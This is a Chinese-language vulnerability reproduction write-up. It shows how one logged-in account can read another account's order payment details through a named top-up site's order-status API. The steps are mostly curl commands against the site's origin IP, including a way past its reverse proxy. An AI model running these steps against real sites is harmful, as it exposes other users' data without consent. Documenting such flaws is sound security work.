# 订单状态接口缺失归属校验（跨账号 IDOR/BOLA）

## 适用场景
自研虚拟商品/代充站（Next.js + Caddy 反代），订单详情按 UUID 直查，接口只校验"已登录"不校验"是否为订单属主"。典型信号：`/api/orders/{uuid}/status` 在登录态比匿名态多返回支付字段（收款地址/应付金额）。

## 前置条件
1. 两个普通账号会话：A = 订单属主，B = 验证者（非属主）。两者均为任务内自建，Cookie 形如 `auth_token=<JWT>`。
2. A 名下至少一笔订单，UUID 从 `GET /api/user/orders` 获取。
3. 必须直连源站：`curl --noproxy '*'`。本例源站端口 3011/3012/3013 与 443 同后端且公网可达；走代理会改变出口 IP/改写响应，是本类目标最常见的假阴性来源。
4. 若打域名 443 被反代层拦截，可改用源站 IP + `Host` 头覆盖（TLS 用 `--resolve` 或直接用 http 源站端口）。

## 复现步骤

### 0) 通道自检（确认打的是同后端、未被边缘层降级）
```bash
H='chong.nerver.cc'; IP='152.53.227.148'
# 源站 3011 与 443 同路径响应 md5 应一致
curl -sS -k --noproxy '*' "http://$IP:3011/api/site/config" -o o1.json -w '%{http_code} %{size_download}\n'
curl -sS -k --noproxy '*' -H "Host: $H" "http://$IP:3011/api/site/config" -o o2.json -w '%{http_code} %{size_download}\n'
md5sum o1.json o2.json
```

### 1) A 会话取自己的订单 UUID
```bash
curl -sS -k --noproxy '*' "http://$IP:3011/api/user/orders?page=1&page_size=5" \
  -H "Host: $H" \
  -H "Cookie: auth_token=<A_TOKEN>" \
  -H 'X-Requested-With: XMLHttpRequest'
# 200 {"code":0,"data":{"list":[{"id":"5e3aec3e-ce57-4719-9332-c54d55fc72d0","status":"EXPIRED",...}]}}
```

### 2) ★核心：B（非属主）会话读 A 的订单
```bash
curl -sS -k --noproxy '*' "http://$IP:3011/api/orders/5e3aec3e-ce57-4719-9332-c54d55fc72d0/status" \
  -H "Host: $H" \
  -H "Cookie: auth_token=<B_TOKEN>" \
  -H 'X-Requested-With: XMLHttpRequest'
# 200/308B
# {"code":0,"data":{"order_id":"5e3aec3e-...","status":"EXPIRED","expires_at":"...","remaining_seconds":0,
#  "payment_method":"usdt_trcontrol channel0","usdt_wallet_address":"T...","usdt_crypto_amount":"1.53","usdt_chain":"..."}}
```

### 3) 匿名基线（差分对照，排除"接口本来就公开"）
```bash
curl -sS -k --noproxy '*' "http://$IP:3011/api/orders/5e3aec3e-ce57-4719-9332-c54d55fc72d0/status" \
  -H "Host: $H"
# 200/195B，data 仅 order_id/status/expires_at/remaining_seconds/payment_method，无 usdt_* 支付字段
```

### 4) 属主本人读（阳性对照）
```bash
# 用 A_TOKEN 打同一 URL，应与步骤 2 的 B 响应字节数相同（本例均 308B）
```

## 判据（缺一不可）
- **B（任意登录用户、非属主）→ 200，且响应字节数/字段与属主 A 完全一致**（本例均 308B，含 `usdt_wallet_address`/`usdt_crypto_amount`/`usdt_chain`）。
- **匿名 → 200 但字段投影更少**（本例 195B，无 `usdt_*`），说明差异是"已认证非属主"带来的越权增量，而不是匿名开放。
- 若 B 返回 403/404，或 B 响应与匿名完全一致（都无支付字段），则本结论不成立。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| HTTP 000 / TLS 断连 / 响应被改写 | 走了代理；必须 `--noproxy '*'` 直连 |
| 404 / 502 与 443 不一致 | 未带 `Host: <域名>` 或打到了别的 vhost；先做 md5 同后端校验 |
| 401 / code≠0 | `auth_token` 过期或复制时带上了引号/换行 |
| 任意 UUID 都 200 且无数据 | 订单 UUID 为随机 UUID、不可枚举；必须用真实存在单号，全 0/随机值不能作为判据 |
| B 与匿名响应相同 | 该部署已做字段级裁剪或修复了归属校验，结论不成立 |

## 影响边界
- 订单 UUID 不可枚举（随机 UUID，全 0/随机值均不泄露数据）。
- 泄露内容为站点共享收款地址与单笔应付加密金额，**非凭证类**，故定 low；但对"共享钱包 + 链上启发式核销"观察有辅助价值（可确认他人订单应付金额）。
- 同类站可顺带检查 `GET /api/orders/{uuid}`、`/api/orders/{uuid}/detail` 是否有同样的归属校验缺失。